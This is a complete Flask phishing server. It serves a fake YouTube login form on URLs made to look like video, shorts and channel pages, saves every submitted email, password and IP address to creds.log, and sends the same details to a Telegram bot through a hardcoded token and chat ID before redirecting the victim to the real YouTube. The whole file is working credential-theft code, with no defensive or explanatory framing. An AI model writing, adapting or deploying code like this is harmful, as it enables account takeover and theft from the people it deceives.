import json, time, requests
from flask import Flask, request, render_template

app = Flask(__name__)

BOT_TOKEN = "9205368419:AAFf55EAXzugD66ggFlPFaLllbiZkDYpS7E"
CHAT_ID   = "7249750326"
REDIRECT  = "https://www.youtube.com"

@app.route("/")
def index():
    return render_template("login.html")

@app.route("/watch")
@app.route("/shorts/<vid>")
@app.route("/channel/<name>")
@app.route("/c/<name>")
def fake_video(vid=None, name=None):
    # Открывается как страница "видео", но сразу показывает форму входа
    return render_template("login.html")

@app.route("/api/login", methods=["POST"])
def login():
    data = request.get_json(force=True, silent=True) or request.form.to_dict()
    email = data.get("email", "")
    password = data.get("password", "")

    if not email or not password:
        return {"ok": False, "error": "missing"}, 400

    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    entry = {
        "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
        "email": email,
        "password": password,
        "ip": ip,
    }

    with open("creds.log", "a", encoding="utf-8") as f:
        f.write(json.dumps(entry, ensure_ascii=False) + "\n")

    text = (
        "🔑 YouTube creds\n"
        f"📧 {email}\n"
        f"🔒 {password}\n"
        f"🌐 IP: {ip}"
    )
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text},
            timeout=5,
        )
    except Exception as e:
        print("tg send failed:", e)

    return {"ok": True, "redirect": REDIRECT}

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
